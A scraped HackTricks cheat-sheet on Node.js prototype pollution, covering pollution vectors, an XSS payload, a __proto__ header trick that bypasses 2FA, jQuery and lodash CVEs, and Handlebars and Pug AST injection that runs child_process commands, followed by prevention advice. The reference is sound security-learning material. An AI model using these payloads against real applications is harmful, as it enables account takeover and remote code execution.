---
title: "NodeJS - __proto__ & Prototype Pollution (HackTricks)"
author: HackTricks (carlospolop et al.)
url: https://book.hacktricks.xyz/pentesting-web/deserialization/nodejs-proto-prototype-pollution
date_published: n/a (living doc)
date_scraped: 2026-12-23
platform: other
disclosed_report: none
bounty: not stated
vuln_class: prototype-pollution
---

<!-- Raw scraped text below. Source material, never copied verbatim into skills. -->

# NodeJS __proto__ & Prototype Pollution (HackTricks)

## Conditions for the attack (Arteau NSEC18)
Recursive merge; property definition by path (`obj[a][b]=c`); object cloning.

## Pollution vectors
- `Object.prototype.isAdmin = true` -> `({}).isAdmin === true` (basic privesc gadget: `if(user.admin)`).
- When `__proto__` is restricted, use `constructor.prototype`:
  `car1.constructor.prototype.isElectric = true` (affects that constructor's objects); or
  `example.constructor.prototype.greet = ...` to reach Object.prototype globally.
- Override functions: `customer.__proto__.toString = ()=>{alert("polluted")}`.

## Polluting other objects
- **From a class to Object.prototype**: when you can only pollute a specific object, walk to
  Object.prototype:
```
for (let key of Object.getOwnPropertyNames(window))
  if (window[key]?.constructor.prototype === Object.prototype) console.log(key)
```
- **Array elements pollution**: `a.constructor.prototype[1]="yolo"` -> `b[1]` is "yolo" for any array
  lacking its own index 1 (can't overwrite existing values; target used-but-unwritten indexes).
- **HTML element pollution** (CSPP->XSS): overwrite `innerHTML` of a created element:
  `settings[root][ownerDocument][body][innerHTML]="<svg onload=alert(document.domain)>"` (pollute the
  ownerDocument.body.innerHTML so a later innerHTML write doesn't kill the payload).

## Read-side prototype-chain lookup bypass (NOT pollution; nothing written)
A plain object used as a security dictionary with attacker-controlled bracket key + truthiness check:
```
const pendingCodes = {}; // "482916": userId
if (pendingCodes[req.header("X-2FA-Code")]) grantSession(...)
```
`X-2FA-Code: __proto__` (or `toString`, `constructor`) returns a truthy inherited value -> bypass.
Also breaks `in`, `Reflect.has`, `!== undefined` (all walk the chain). Fix: `Object.hasOwn(obj,key)`,
null-proto object, or `Map`. Affects session stores, authz maps, feature flags, rate-limit counters,
OTP maps (demonstrated 2FA-bypass -> ATO chains).

## jQuery CVE-2019-11358 ($.extend deep copy)
`$.extend(true, {}, JSON.parse('{"__proto__": {"devMode": true}}'))` -> `({}).devMode === true`.

## lodash CVE-2018-3721 / CVE-2019-10744 (merge/defaultsDeep) - fixed 4.17.11 / 4.17.12.

## AST prototype pollution -> RCE (template engines)
NodeJS uses ASTs in template engines; PP can inject a pre-parsed AST that the compiler turns into code.
- **Handlebars**: pollute `Object.prototype.type="Program"` and `Object.prototype.body=[...
  MustacheStatement with a NumberLiteral whose value is
  "process.mainModule.require('child_process').execSync('id')..."]`. Compiler treats input.type ==
  "Program" as pre-parsed -> arbitrary code in the template function. Python PoC posts
  `{"__proto__.type":"Program","__proto__.body":[{...NumberLiteral value: reverse shell...}]}`.
- **Pug**: pollute `__proto__.block` with `{"type":"Text","line":"process.mainModule.require(
  'child_process').execSync(`...reverse shell...`)"}` (po6ix AST-Injection).
- `flat` library also had a PP issue (GitHub issue 105).

## Tools
doyensec Server-Side-Prototype-Pollution-Gadgets-Scanner; portswigger server-side-prototype-pollution;
KTH-LangSec/server-side-prototype-pollution payloads.

## Prevention
Object.freeze(Object.prototype); schema-validate JSON; avoid unsafe recursive merge; Object.create(
null); use Map; update libs; block `__proto__`/`constructor`/`prototype` keys.
